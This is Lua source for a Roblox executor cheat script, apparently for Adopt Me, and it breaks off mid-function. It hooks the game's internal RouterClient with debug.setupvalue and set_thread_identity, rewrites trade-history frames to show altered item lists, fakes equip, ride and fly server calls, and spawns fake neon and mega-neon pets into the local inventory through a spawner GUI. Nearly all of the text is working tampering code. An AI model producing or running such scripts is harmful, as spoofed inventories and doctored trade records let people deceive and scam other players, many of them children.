
local v1 = debug.getupvalue(require(game.ReplicatedStorage.Fsys).load('RouterClient').init, 7)
local v2, v3, v4 = pairs(v1)
local u5 = {}

while true do
    local v6

    v4, v6 = v2(v3, v4)

    if v4 == nil then
        break
    end

    v6.Name = v4
    u5[v4] = v6
end

local v7 = require(game:GetService('ReplicatedStorage'):WaitForChild('Fsys'))
local _UIManager = v7.load('UIManager')
local _toys = v7.load('ClientData').get('inventory').toys
local v10, v11, u12 = pairs(_toys)
local v13 = nil

while true do
    local v14

    u12, v14 = v10(v11, u12)

    if u12 == nil then
        u12 = v13

        break
    end
    if v14.id == 'trade_license' then
        break
    end
end

local v19 = {
    ['ToolAPI/Equip'] = function(p15, p16, ...)
        if p16 == u12 then
            _UIManager.set_app_visibility('TradeHistoryApp', true)
        end

        return u5['ToolAPI/Equip'](p15, p16, ...)
    end,
    ['ToolAPI/Unequip'] = function(p17, p18)
        if p18 == u12 then
            _UIManager.set_app_visibility('TradeHistoryApp', false)
        end

        return u5['ToolAPI/Unequip'](p17, p18)
    end,
}

debug.setupvalue(require(game.ReplicatedStorage.Fsys).load('RouterClient').init, 7, setmetatable(v19, {
    __index = u5,
    __newindex = function(p20, p21, p22)
        if p21 == 'ToolAPI/Equip' or p21 == 'ToolAPI/Unequip' then
            rawset(p20, p21, p22)
        else
            u5[p21] = p22
        end
    end,
}))

local _Players = game:GetService('Players')
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _UIManager2 = require(_ReplicatedStorage:WaitForChild('Fsys')).load('UIManager')
local _TradeHistoryApp = _UIManager2.apps.TradeHistoryApp
local _TradeApp = _UIManager2.apps.TradeApp
local _LocalPlayer = _Players.LocalPlayer

if _TradeHistoryApp._ORIGINAL_create_trade_frame then
    _TradeHistoryApp._create_trade_frame = _TradeHistoryApp._ORIGINAL_create_trade_frame
end
if _TradeApp._ORIGINAL_change_local_trade_state then
    _TradeApp._change_local_trade_state = _TradeApp._ORIGINAL_change_local_trade_state
end
if _TradeApp._ORIGINAL_overwrite_local_trade_state then
    _TradeApp._overwrite_local_trade_state = _TradeApp._ORIGINAL_overwrite_local_trade_state
end

_TradeHistoryApp._ORIGINAL_create_trade_frame = _TradeHistoryApp._create_trade_frame
_TradeApp._ORIGINAL_change_local_trade_state = _TradeApp._change_local_trade_state
_TradeApp._ORIGINAL_overwrite_local_trade_state = _TradeApp._overwrite_local_trade_state

local u29 = {}

function _TradeApp._change_local_trade_state(p30, p31, ...)
    local v32 = p30:_get_local_trade_state()

    if v32 and v32.trade_id then
        if v32.sender ~= _LocalPlayer or not p31.sender_offer then
            if v32.recipient == _LocalPlayer and p31.recipient_offer then
                u29[v32.trade_id] = {
                    items = table.clone(p31.recipient_offer.items),
                    isSender = false,
                }
            end
        else
            u29[v32.trade_id] = {
                items = table.clone(p31.sender_offer.items),
                isSender = true,
            }
        end
    end

    return _TradeApp._ORIGINAL_change_local_trade_state(p30, p31, ...)
end
function _TradeApp._overwrite_local_trade_state(p33, p34, ...)
    if not p34 and _TradeApp._last_trade_id then
        u29[_TradeApp._last_trade_id] = nil
    end

    return _TradeApp._ORIGINAL_overwrite_local_trade_state(p33, p34, ...)
end
function _TradeHistoryApp._create_trade_frame(p35, p36, ...)
    if not (p36.trade_id and u29[p36.trade_id]) then
        return p35:_ORIGINAL_create_trade_frame(p36, ...)
    end

    local v37 = u29[p36.trade_id]
    local v38 = table.clone(p36)

    if v37.isSender then
        v38.sender_items = table.clone(v37.items)
    else
        v38.recipient_items = table.clone(v37.items)
    end

    return p35:_ORIGINAL_create_trade_frame(v38, ...)
end

local _ReplicatedStorage2 = game:GetService('ReplicatedStorage')
local _Players2 = game:GetService('Players')
local _UIManager3 = require(_ReplicatedStorage2:WaitForChild('Fsys')).load('UIManager')
local u42 = nil
local __overwrite_local_trade_state = _UIManager3.apps.TradeApp._overwrite_local_trade_state

function _UIManager3.apps.TradeApp._overwrite_local_trade_state(p44, p45, ...)
    if p45 then
        local v46 = p45.sender == _Players2.LocalPlayer and p45.sender_offer

        if not v46 then
            if p45.recipient ~= _Players2.LocalPlayer then
                v46 = false
            else
                v46 = p45.recipient_offer
            end
        end
        if v46 and u42 then
            v46.items = u42
        end
    else
        u42 = nil
    end

    return __overwrite_local_trade_state(p44, p45, ...)
end

local __change_local_trade_state = _UIManager3.apps.TradeApp._change_local_trade_state

function _UIManager3.apps.TradeApp._change_local_trade_state(p48, p49, ...)
    local _local_trade_state = _UIManager3.apps.TradeApp.local_trade_state
    local v51 = _local_trade_state and (_local_trade_state.sender == _Players2.LocalPlayer and 'sender_offer' or (_local_trade_state.recipient == _Players2.LocalPlayer and 'recipient_offer' or false))

    if v51 then
        local v52 = p49[v51]

        if v52 and v52.items then
            u42 = v52.items
        end
    end

    return __change_local_trade_state(p48, p49, ...)
end

local _TweenService = game:GetService('TweenService')
local _LocalPlayer2 = game:GetService('Players').LocalPlayer
local _RunService = game:GetService('RunService')
local u56 = {
    F = false,
    R = false,
    N = false,
    M = false,
}
local _ = {
    Color3.fromRGB(170, 0, 255),
    Color3.fromRGB(0, 255, 100),
    Color3.fromRGB(0, 200, 255),
    Color3.fromRGB(255, 50, 150),
}

task.spawn(function()
    local _load = require(game.ReplicatedStorage:WaitForChild('Fsys')).load

    set_thread_identity(2)

    local _ClientData = _load('ClientData')
    local _KindDB = _load('KindDB')
    local _RouterClient = _load('RouterClient')
    local _DownloadClient = _load('DownloadClient')
    local _AnimationManager = _load('AnimationManager')
    local _newPetRigs = _load('new:PetRigs')

    set_thread_identity(8)

    local u64 = {}
    local u65 = {}
    local u66 = nil
    local u67 = nil
    local u68 = nil

    local function u73(p69, p70)
        local v71 = _ClientData.get(p69)
        local v72 = table.clone(v71)

        _ClientData.predict(p69, p70(v72))
    end
    local function u74()
        return game:GetService('HttpService'):GenerateGUID(false)
    end
    local function u77(p75)
        if u64[p75] then
            return u64[p75]
        end

        local v76 = _DownloadClient.promise_download_copy('Pets', p75):expect()

        u64[p75] = v76

        return v76
    end
    local function u83(p78, p79)
        local v80 = u74()
        local v81 = _KindDB[p78]

        if not v81 then
            warn('Pet ID not found: ' .. p78)

            return nil
        end

        set_thread_identity(2)

        local v82 = {
            unique = v80,
            category = 'pets',
            id = p78,
            kind = v81.kind,
            newness_order = math.random(1, 900000),
            properties = p79 or {},
        }

        _ClientData.get('inventory').pets[v80] = v82

        set_thread_identity(8)

        u65[v80] = {
            data = v82,
            model = nil,
        }

        return v82
    end
    local function u88(p84)
        local v85 = u74()
        local v86 = _KindDB[p84]

        if not v86 then
            warn('Toy ID not found: ' .. p84)

            return nil
        end

        set_thread_identity(2)

        local v87 = {
            unique = v85,
            category = 'toys',
            id = p84,
            kind = v86.kind,
            newness_order = math.random(1, 900000),
            properties = {},
        }

        _ClientData.get('inventory').toys[v85] = v87

        set_thread_identity(8)

        return v87
    end
    local function u97(p89, p90)
        local _PetModel = p89:FindFirstChild('PetModel')

        if _PetModel then
            local v92, v93, v94 = pairs(p90.neon_parts)

            while true do
                local v95

                v94, v95 = v92(v93, v94)

                if v94 == nil then
                    break
                end

                local v96 = _newPetRigs.get(_PetModel).get_geo_part(_PetModel, v94)

                v96.Material = v95.Material
                v96.Color = v95.Color
            end
        end
    end
    local function u100(p98)
        u73('pet_char_wrappers', function(p99)
            p98.unique = #p99 + 1
            p98.index = #p99 + 1
            p99[#p99 + 1] = p98

            return p99
        end)
    end
    local function u103(p101)
        u73('pet_state_managers', function(p102)
            p102[#p102 + 1] = p101

            return p102
        end)
    end
    local function u110(p104, p105)
        local v106, v107, v108 = pairs(p104)

        while true do
            local v109

            v108, v109 = v106(v107, v108)

            if v108 == nil then
                break
            end
            if p105(v109, v108) then
                return v108
            end
        end

        return nil
    end
    local function u119(p111)
        u73('pet_char_wrappers', function(p112)
            local v114 = u110(p112, function(p113)
                return p113.pet_unique == p111
            end)

            if not v114 then
                return p112
            end

            table.remove(p112, v114)

            local v115, v116, v117 = pairs(p112)

            while true do
                local v118

                v117, v118 = v115(v116, v117)

                if v117 == nil then
                    break
                end

                v118.unique = v117
                v118.index = v117
            end

            return p112
        end)
    end
    local function u126(p120)
        local u121 = u65[p120]

        if u121 then
            if u121.model then
                u73('pet_state_managers', function(p122)
                    local v124 = u110(p122, function(p123)
                        return p123.char == u121.model
                    end)

                    if not v124 then
                        return p122
                    end

                    local v125 = table.clone(p122)

                    v125[v124] = table.clone(v125[v124])
                    v125[v124].states = {}

                    return v125
                end)
            end
        else
            return
        end
    end
    local function u135(p127, p128)
        local u129 = u65[p127]

        if u129 then
            if u129.model then
                u73('pet_state_managers', function(p130)
                    local v132 = u110(p130, function(p131)
                        return p131.char == u129.model
                    end)

                    if not v132 then
                        return p130
                    end

                    local v133 = table.clone(p130)

                    v133[v132] = table.clone(v133[v132])

                    local v134 = {
                        {id = p128},
                    }

                    v133[v132].states = v134

                    return v133
                end)
            end
        else
            return
        end
    end
    local function u141(p136)
        local _Character = game.Players.LocalPlayer.Character

        if not _Character then
            return false
        end
        if not _Character.PrimaryPart then
            return false
        end

        local _RidePosition = p136:FindFirstChild('RidePosition', true)

        if not _RidePosition then
            return false
        end

        local _Attachment = Instance.new('Attachment')

        _Attachment.Parent = _RidePosition
        _Attachment.Position = Vector3.new(0, 1.237, 0)
        _Attachment.Name = 'SourceAttachment'

        local _RigidConstraint = Instance.new('RigidConstraint')

        _RigidConstraint.Name = 'StateConnection'
        _RigidConstraint.Attachment0 = _Attachment
        _RigidConstraint.Attachment1 = _Character.PrimaryPart.RootAttachment
        _RigidConstraint.Parent = _Character

        return true
    end
    local function u144()
        u73('state_manager', function(p142)
            local v143 = table.clone(p142)

            v143.states = {}
            v143.is_sitting = false

            return v143
        end)
    end
    local function u148(p145)
        u73('state_manager', function(p146)
            local v147 = table.clone(p146)

            v147.states = {
                {id = p145},
            }
            v147.is_sitting = true

            return v147
        end)
    end
    local function u154(p149)
        local u150 = u65[p149]

        if u150 then
            if u150.model then
                u73('pet_state_managers', function(p151)
                    local v153 = u110(p151, function(p152)
                        return p152.char == u150.model
                    end)

                    if not v153 then
                        return p151
                    end

                    table.remove(p151, v153)

                    return p151
                end)
            end
        else
            return
        end
    end
    local function u162(p155)
        local v156 = u65[p155]

        if v156 then
            if v156.model then
                if u68 then
                    u68:Stop()
                    u68:Destroy()
                end

                local _SourceAttachment = v156.model:FindFirstChild('SourceAttachment', true)

                if _SourceAttachment then
                    _SourceAttachment:Destroy()
                end
                if game.Players.LocalPlayer.Character then
                    local v158, v159, v160 = pairs(game.Players.LocalPlayer.Character:GetDescendants())

                    while true do
                        local v161

                        v160, v161 = v158(v159, v160)

                        if v160 == nil then
                            break
                        end
                        if v161:IsA('BasePart') and v161:GetAttribute('HaveMass') then
                            v161.Massless = false
                        end
                    end
                end

                u126(p155)
                u144()
                v156.model:ScaleTo(1)

                u67 = nil
            end
        else
            return
        end
    end
    local function u172(p163, p164, p165)
        local v166 = u65[p163]

        if v166 then
            if v166.model then
                local _LocalPlayer3 = game.Players.LocalPlayer

                if _LocalPlayer3.Character then
                    if _LocalPlayer3.Character.PrimaryPart then
                        u67 = p163

                        u135(p163, p165)
                        u148(p164)
                        v166.model:ScaleTo(2)
                        u141(v166.model)

                        u68 = _LocalPlayer3.Character.Humanoid.Animator:LoadAnimation(_AnimationManager.get_track('PlayerRidingPet'))
                        _LocalPlayer3.Character.Humanoid.Sit = true

                        local v168, v169, v170 = pairs(_LocalPlayer3.Character:GetDescendants())

                        while true do
                            local v171

                            v170, v171 = v168(v169, v170)

                            if v170 == nil then
                                break
                            end
                            if v171:IsA('BasePart') and v171.Massless == false then
                                v171.Massless = true

                                v171:SetAttribute('HaveMass', true)
                            end
                        end

                        u68:Play()
                    end
                else
                    return
                end
            else
                return
            end
        else
            return
        end
    end
    local function u174(p173)
        u172(p173, 'PlayerFlyingPet', 'PetBeingFlown')
    end
    local function u176(p175)
        u172(p175, 'PlayerRidingPet', 'PetBeingRidden')
    end
    local function u179(p177)
        local v178 = u65[p177.unique]

        if v178 then
            if v178.model then
                u162(p177.unique)
                u119(p177.unique)
                u154(p177.unique)
                v178.model:Destroy()

                v178.model = nil
                u66 = nil
            end
        else
            return
        end
    end
    local function u182(p180)
        if p180.category ~= 'pets' then
            local _ = oldGet('ToolAPI/Equip').InvokeServer
            local _ = p180.unique
        else
            if u66 then
                u179(u66)
            end

            local v181 = u77(p180.kind):Clone()

            v181.Parent = workspace
            u65[p180.unique].model = v181

            if p180.properties.neon or p180.properties.mega_neon then
                u97(v181, _KindDB[p180.kind])
            end

            u66 = p180

            u100({
                char = v181,
                mega_neon = p180.properties.mega_neon,
                neon = p180.properties.neon,
                player = game.Players.LocalPlayer,
                entity_controller = game.Players.LocalPlayer,
                controller = game.Players.LocalPlayer,
                rp_name = p180.properties.rp_name or '',
                pet_trick_level = p180.properties.pet_trick_level,
                pet_unique = p180.unique,
                pet_id = p180.id,
                location = {
                    full_destination_id = 'housing',
                    destination_id = 'housing',
                    house_owner = game.Players.LocalPlayer,
                },
                pet_progression = {
                    age = math.random(1, 900000),
                    percentage = math.random(0.01, 0.99),
                },
                are_colors_sealed = false,
                is_pet = true,
            })
            u103({
                char = v181,
                player = game.Players.LocalPlayer,
                store_key = 'pet_state_managers',
                is_sitting = false,
                chars_connected_to_me = {},
                states = {},
            })
        end
    end

    local _get = _RouterClient.get

    local function v185(p184)
        return {
            InvokeServer = function(_, ...)
                return p184(...)
            end,
        }
    end

    local u189 = v185(function(p186, p187)
        local v188 = u65[p186]

        if not v188 then
            return _get('ToolAPI/Equip'):InvokeServer(p186, p187)
        end

        u182(v188.data)

        return true, {
            action = 'equip',
            is_server = true,
        }
    end)
    local u192 = v185(function(p190)
        local v191 = u65[p190]

        if not v191 then
            return _get('ToolAPI/Unequip'):InvokeServer(p190)
        end

        u179(v191.data)

        return true, {
            action = 'unequip',
            is_server = true,
        }
    end)
    local u194 = v185(function(p193)
        u176(p193.pet_unique)
    end)
    local u196 = v185(function(p195)
        u174(p195.pet_unique)
    end)
    local u197 = v185(function()
        u162(u67)
    end)
    local u199 = (function(p198)
        return {
            FireServer = function(_, ...)
                return p198(...)
            end,
        }
    end)(function()
        u162(u67)
    end)

    function _RouterClient.get(p200)
        if p200 == 'ToolAPI/Equip' then
            return u189
        elseif p200 == 'ToolAPI/Unequip' then
            return u192
        elseif p200 == 'AdoptAPI/RidePet' then
            return u194
        elseif p200 == 'AdoptAPI/FlyPet' then
            return u196
        elseif p200 == 'AdoptAPI/ExitSeatStatesYield' then
            return u197
        elseif p200 == 'AdoptAPI/ExitSeatStates' then
            return u199
        else
            return _get(p200)
        end
    end

    local v201, v202, v203 = pairs(_ClientData.get('pet_char_wrappers'))
    local v204 = _get

    while true do
        local v205

        v203, v205 = v201(v202, v203)

        if v203 == nil then
            break
        end

        v204('ToolAPI/Unequip'):InvokeServer(v205.pet_unique)
    end

    local _InventoryDB = require(game.ReplicatedStorage.Fsys).load('InventoryDB')

    function GetPetByName(p207)
        local v208, v209, v210 = pairs(_InventoryDB.pets)

        while true do
            local v211

            v210, v211 = v208(v209, v210)

            if v210 == nil then
                break
            end
            if v211.name:lower() == p207:lower() then
                return v211.id
            end
        end

        return false
    end
    function GetToyByName(p212)
        local v213, v214, v215 = pairs(_InventoryDB.toys)

        while true do
            local v216

            v215, v216 = v213(v214, v215)

            if v215 == nil then
                break
            end
            if v216.name:lower() == p212:lower() then
                return v216.id
            end
        end

        return false
    end

    local _ScreenGui = Instance.new('ScreenGui')

    _ScreenGui.Name = 'SkaiAdmSpawner'
    _ScreenGui.Parent = _LocalPlayer2:WaitForChild('PlayerGui')

    local _Frame = Instance.new('Frame')

    _Frame.Size = UDim2.new(0, 320, 0, 300)
    _Frame.Position = UDim2.new(0.5, -160, 0.4, -150)
    _Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
    _Frame.BackgroundTransparency = 1
    _Frame.BorderSizePixel = 0
    _Frame.ZIndex = 1
    _Frame.Parent = _ScreenGui

    local _UICorner = Instance.new('UICorner')

    _UICorner.CornerRadius = UDim.new(0, 10)
    _UICorner.Parent = _Frame

    local _UIStroke = Instance.new('UIStroke')

    _UIStroke.Color = Color3.fromRGB(170, 0, 255)
    _UIStroke.Thickness = 3
    _UIStroke.Transparency = 0
    _UIStroke.Parent = _Frame

    local _Frame2 = Instance.new('Frame')

    _Frame2.Size = UDim2.new(0, 330, 0, 310)
    _Frame2.BackgroundColor3 = Color3.new(0, 0, 0)
    _Frame2.BackgroundTransparency = 0
    _Frame2.BorderSizePixel = 0
    _Frame2.ZIndex = 0
    _Frame2.Parent = _ScreenGui

    local _UICorner2 = Instance.new('UICorner')

    _UICorner2.CornerRadius = UDim.new(0, 15.5)
    _UICorner2.Parent = _Frame2

    local v223 = _Frame

    _Frame.GetPropertyChangedSignal(v223, 'Position'):Connect(function()
        _Frame2.Position = UDim2.new(_Frame.Position.X.Scale, _Frame.Position.X.Offset - 5, _Frame.Position.Y.Scale, _Frame.Position.Y.Offset - 5)
    end)

    _Frame2.Position = UDim2.new(_Frame.Position.X.Scale, _Frame.Position.X.Offset - 5, _Frame.Position.Y.Scale, _Frame.Position.Y.Offset - 5)

    local u224 = {
        Color3.fromRGB(170, 0, 255),
        Color3.fromRGB(120, 0, 255),
        Color3.fromRGB(0, 100, 255),
        Color3.fromRGB(0, 200, 255),
        Color3.fromRGB(0, 255, 150),
        Color3.fromRGB(0, 255, 100),
        Color3.fromRGB(255, 100, 0),
        Color3.fromRGB(255, 50, 150),
    }
    local u225 = 4
    local u226 = 1

    local function u228()
        local v227 = u226 % #u224 + 1

        _TweenService:Create(_UIStroke, TweenInfo.new(u225, Enum.EasingStyle.Linear, Enum.EasingDirection.Out), {
            Color = u224[v227],
        }):Play()

        u226 = v227

        wait(u225)
        u228()
    end

    coroutine.wrap(u228)()

    local _TextLabel = Instance.new('TextLabel')

    _TextLabel.Size = UDim2.new(1, 0, 0, 25)
    _TextLabel.BackgroundTransparency = 1
    _TextLabel.Text = 'm0_3a DC'
    _TextLabel.Font = Enum.Font.FredokaOne
    _TextLabel.TextSize = 20
    _TextLabel.TextColor3 = Color3.fromRGB(240, 240, 255)
    _TextLabel.Parent = _Frame

    local _Frame3 = Instance.new('Frame')

    _Frame3.Size = UDim2.new(1, 0, 0, 30)
    _Frame3.BackgroundTransparency = 1
    _Frame3.Parent = _Frame

    local _TextButton = Instance.new('TextButton')

    _TextButton.Size = UDim2.new(0.5, 0, 1, 0)
    _TextButton.Position = UDim2.new(0, 0, 0, 0)
    _TextButton.Text = 'Pets'
    _TextButton.BackgroundColor3 = Color3.fromRGB(60, 60, 80)
    _TextButton.BackgroundTransparency = 0.1
    _TextButton.Font = Enum.Font.FredokaOne
    _TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton.TextSize = 16
    _TextButton.Parent = _Frame3

    local _TextButton2 = Instance.new('TextButton')

    _TextButton2.Size = UDim2.new(0.5, 0, 1, 0)
    _TextButton2.Position = UDim2.new(0.5, 0, 0, 0)
    _TextButton2.Text = 'Toys'
    _TextButton2.BackgroundColor3 = Color3.fromRGB(60, 60, 80)
    _TextButton2.BackgroundTransparency = 0.1
    _TextButton2.Font = Enum.Font.FredokaOne
    _TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton2.TextSize = 16
    _TextButton2.Parent = _Frame3

    local _UICorner3 = Instance.new('UICorner')

    _UICorner3.CornerRadius = UDim.new(0, 6)
    _UICorner3.Parent = _TextButton
    _UICorner3:Clone().Parent = _TextButton2

    local _UIStroke2 = Instance.new('UIStroke')

    _UIStroke2.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke2.Thickness = 1.5
    _UIStroke2.Transparency = 0.1
    _UIStroke2.Parent = _TextButton
    _UIStroke2:Clone().Parent = _TextButton2

    local _UIStroke3 = Instance.new('UIStroke')

    _UIStroke3.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke3.Color = Color3.new(0, 0, 0)
    _UIStroke3.Thickness = 1.5
    _UIStroke3.Transparency = 0
    _UIStroke3.Parent = _TextButton
    _UIStroke3:Clone().Parent = _TextButton2

    local _Frame4 = Instance.new('Frame')

    _Frame4.Size = UDim2.new(1, 0, 1, -55)
    _Frame4.Position = UDim2.new(0, 0, 0, 55)
    _Frame4.BackgroundTransparency = 1
    _Frame4.Visible = true
    _Frame4.Parent = _Frame

    local _Frame5 = Instance.new('Frame')

    _Frame5.Size = UDim2.new(1, 0, 1, -55)
    _Frame5.Position = UDim2.new(0, 0, 0, 55)
    _Frame5.BackgroundTransparency = 1
    _Frame5.Visible = false
    _Frame5.Parent = _Frame

    _TextButton.MouseButton1Click:Connect(function()
        _Frame4.Visible = true
        _Frame5.Visible = false
        _TextButton.BackgroundColor3 = Color3.fromRGB(80, 80, 100)
        _TextButton2.BackgroundColor3 = Color3.fromRGB(60, 60, 80)
    end)
    _TextButton2.MouseButton1Click:Connect(function()
        _Frame4.Visible = false
        _Frame5.Visible = true
        _TextButton.BackgroundColor3 = Color3.fromRGB(60, 60, 80)
        _TextButton2.BackgroundColor3 = Color3.fromRGB(80, 80, 100)
    end)

    _TextButton.BackgroundColor3 = Color3.fromRGB(80, 80, 100)
    _TextButton2.BackgroundColor3 = Color3.fromRGB(60, 60, 80)

    local _TextBox = Instance.new('TextBox')

    _TextBox.Size = UDim2.new(0.85, 0, 0, 28)
    _TextBox.Position = UDim2.new(0.075, 0, 0.1, 0)
    _TextBox.BackgroundColor3 = Color3.fromRGB(40, 40, 50)
    _TextBox.BackgroundTransparency = 0.2
    _TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextBox.TextSize = 14
    _TextBox.Font = Enum.Font.FredokaOne
    _TextBox.PlaceholderText = 'Enter Pet Name to Spawn'
    _TextBox.Text = ''
    _TextBox.ClearTextOnFocus = false
    _TextBox.Parent = _Frame4

    local _UICorner4 = Instance.new('UICorner')

    _UICorner4.CornerRadius = UDim.new(0, 6)
    _UICorner4.Parent = _TextBox

    local _UIStroke4 = Instance.new('UIStroke')

    _UIStroke4.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke4.Color = Color3.new(0, 0, 0)
    _UIStroke4.Thickness = 1.2
    _UIStroke4.Transparency = 0
    _UIStroke4.Parent = _TextBox

    local _UIStroke5 = Instance.new('UIStroke')

    _UIStroke5.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    _UIStroke5.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke5.Thickness = 2.2
    _UIStroke5.Transparency = 0.25
    _UIStroke5.Parent = _TextBox

    local u242 = {}
    local u243 = {}

    (function()
        local _InventoryDB2 = require(game.ReplicatedStorage.Fsys).load('InventoryDB')
        local v245, v246, v247 = pairs(_InventoryDB2)

        while true do
            local v248

            v247, v248 = v245(v246, v247)

            if v247 == nil then
                break
            end
            if v247 == 'pets' then
                local v249, v250, v251 = pairs(v248)

                while true do
                    local v252

                    v251, v252 = v249(v250, v251)

                    if v251 == nil then
                        break
                    end

                    u242[#u242 + 1] = v252.name
                    u243[#u243 + 1] = v252.name:lower():gsub('%s+', '')
                end

                break
            end
        end
    end)()

    local u253 = {
        NEUTRAL = Color3.fromRGB(220, 220, 255),
        VALID = Color3.fromRGB(120, 255, 150),
        INVALID = Color3.fromRGB(255, 120, 120),
    }
    local u254 = nil

    local function u261(p255)
        local v256 = #p255
        local v257 = 1
        local v258 = ''

        while v257 <= v256 do
            if p255:sub(v257, v257):match('%S') then
                local v259 = v257

                while v257 <= v256 and p255:sub(v257, v257):match('%S') do
                    v257 = v257 + 1
                end

                local v260 = p255:sub(v259, v257 - 1)

                if #v260 > 0 then
                    v260 = v260:sub(1, 1):upper() .. v260:sub(2):lower()
                end

                v258 = v258 .. v260
            else
                v258 = v258 .. p255:sub(v257, v257)
                v257 = v257 + 1
            end
        end

        return v258
    end

    local u262 = 1

    local function u264(p263)
        if u254 then
            u254:Cancel()
        end

        u254 = _TweenService:Create(_UIStroke5, TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Color = p263})

        u254:Play()
    end

    local v265 = _TextBox

    _TextBox.GetPropertyChangedSignal(v265, 'Text'):Connect(function()
        u262 = _TextBox.CursorPosition

        local _Text = _TextBox.Text
        local v267 = u261(_Text)

        if v267 ~= _Text then
            _TextBox.Text = v267

            local v268 = #v267 - #_Text

            _TextBox.CursorPosition = math.max(1, math.min(u262 + v268, #v267 + 1))

            return
        end

        local _Text2 = _TextBox.Text
        local _s = _Text2:lower():gsub('%s+', '')
        local v271, v272, v273 = ipairs(u242)
        local v274 = false

        while true do
            local v275

            v273, v275 = v271(v272, v273)

            if v273 == nil then
                break
            end
            if v275:lower() == _Text2:lower() then
                v274 = true

                break
            end
        end

        local v276 = table.find(u243, _s) ~= nil
        local v277

        if _Text2 == '' then
            v277 = u253.NEUTRAL
        elseif v274 then
            v277 = u253.VALID
        elseif v276 then
            v277 = u253.VALID
        else
            v277 = u253.INVALID
        end

        u264(v277)
    end)
    u264(u253.NEUTRAL)

    local u278 = {
        'Shadow Dragon',
        'Bat Dragon',
        'Frost Dragon',
        'Giraffe',
        'Owl',
        'Parrot',
        'Crow',
        'Evil Unicorn',
        'Arctic Reindeer',
        'Hedgehog',
        'Dalmatian',
        'Turtle',
        'Kangaroo',
        'Lion',
        'Elephant',
        'Rhino',
        'Chocolate Chip Bat Dragon',
        'Cow',
        'Blazing Lion',
        'African Wild Dog',
        'Flamingo',
        'Diamond Butterfly',
        'Mini Pig',
        'Caterpillar',
        'Albino Monkey',
        'Candyfloss Chick',
        'Pelican',
        'Blue Dog',
        'Pink Cat',
        'Haetae',
        'Peppermint Penguin',
        'Winged Tiger',
        'Sugar Glider',
        'Shark Puppy',
        'Goat',
        'Sheeeeep',
        'Lion Cub',
        'Nessie',
        'Flamingo',
        'Frostbite Bear',
        'Balloon Unicorn',
        'Honey Badger',
        'Hot Doggo',
        'Crocodile',
        'Hare',
        'Ram',
        'Yeti',
        'Meetkat',
        'Jellyfish',
        'Happy Clown',
        'Orchid Butterfly',
        'Many Mackerel',
        'Strawberry Shortcake Bat Dragon',
        'Zombie Buffalo',
        'Fairy Bat Dragon',
    }
    local _TextButton3 = Instance.new('TextButton')

    _TextButton3.Size = UDim2.new(0.6, 0, 0, 25)
    _TextButton3.Position = UDim2.new(0.2, 0, 0.6, 0)
    _TextButton3.Text = 'Spawn High Tier'
    _TextButton3.BackgroundColor3 = Color3.fromRGB(200, 0, 200)
    _TextButton3.BackgroundTransparency = 0.1
    _TextButton3.Font = Enum.Font.FredokaOne
    _TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton3.TextSize = 16
    _TextButton3.Parent = _Frame4

    local _UICorner5 = Instance.new('UICorner')

    _UICorner5.CornerRadius = UDim.new(0, 8)
    _UICorner5.Parent = _TextButton3

    local _UIStroke6 = Instance.new('UIStroke')

    _UIStroke6.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    _UIStroke6.Color = Color3.fromRGB(255, 255, 255)
    _UIStroke6.Thickness = 1.5
    _UIStroke6.Transparency = 0.1
    _UIStroke6.Parent = _TextButton3

    local _UIStroke7 = Instance.new('UIStroke')

    _UIStroke7.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    _UIStroke7.Color = Color3.new(0, 0, 0)
    _UIStroke7.Thickness = 1.5
    _UIStroke7.Transparency = 0
    _UIStroke7.Parent = _TextButton3

    local u283 = {
        BackgroundColor3 = _TextButton3.BackgroundColor3,
        BackgroundTransparency = _TextButton3.BackgroundTransparency,
        StrokeColor = Color3.fromRGB(255, 255, 255),
        StrokeThickness = 1.5,
        StrokeTransparency = 0.1,
    }
    local u284 = {
        endTime = 0,
        tween = nil,
        resetTween = nil,
    }

    _TextButton3.MouseEnter:Connect(function()
        if u284.endTime < os.clock() then
            _TextButton3.BackgroundColor3 = Color3.fromRGB(220, 0, 220)

            _TweenService:Create(_UIStroke6, TweenInfo.new(0.2), {
                Thickness = 2,
                Transparency = 0.05,
            }):Play()
        end
    end)
    _TextButton3.MouseLeave:Connect(function()
        if u284.endTime < os.clock() then
            _TextButton3.BackgroundColor3 = u283.BackgroundColor3

            _TweenService:Create(_UIStroke6, TweenInfo.new(0.2), {
                Thickness = u283.StrokeThickness,
                Transparency = u283.StrokeTransparency,
            }):Play()
        end
    end)
    _TextButton3.MouseButton1Click:Connect(function()
        local v285 = os.clock()
        local v286 = 1.5
        local v287 = v285 < u284.endTime

        if v287 then
            u284.intensity = math.min(u284.intensity + 0.3, 1.5)
            v286 = 1.5
        else
            u284.intensity = 1
        end
        if u284.strokeTween then
            u284.strokeTween:Cancel()
        end
        if u284.resetThread then
            coroutine.close(u284.resetThread)
        end

        local v288 = Color3.fromRGB(255, 50, 50)
        local v289, v290, v291 = ipairs(u278)
        local v292 = false

        while true do
            local v293

            v291, v293 = v289(v290, v291)

            if v291 == nil then
                break
            end

            local v294 = GetPetByName(v293)

            if v294 then
                if u56.M then
                    u83(v294, {
                        pet_trick_level = math.random(1, 5),
                        mega_neon = true,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })

                    v292 = true
                elseif u56.N then
                    u83(v294, {
                        pet_trick_level = math.random(0, 5),
                        neon = true,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })

                    v292 = true
                else
                    u83(v294, {
                        pet_trick_level = math.random(1, 5),
                        neon = false,
                        mega_neon = false,
                        rideable = u56.R,
                        flyable = u56.F,
                        age = math.random(1, 900000),
                        ailments_completed = 0,
                        rp_name = '',
                    })

